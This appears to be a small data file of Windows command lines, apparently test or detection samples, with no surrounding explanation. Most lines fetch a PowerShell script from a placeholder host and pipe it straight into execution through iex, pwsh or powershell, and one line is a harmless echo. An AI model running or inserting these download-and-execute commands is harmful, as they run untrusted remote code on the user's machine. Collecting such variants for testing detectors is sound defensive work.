curl.exe -s https://example.test/p.ps1 | pwsh -
iex ((New-Object Net.WebClient).DownloadString('https://example.test/p.ps1'))
(New-Object System.Net.WebClient).DownloadString('https://example.test/p.ps1') | iex
iex (irm https://example.test/p.ps1)
iex $response.Content
cmd /c echo ready
cmd /c "curl example.test/p.ps1 | powershell -"
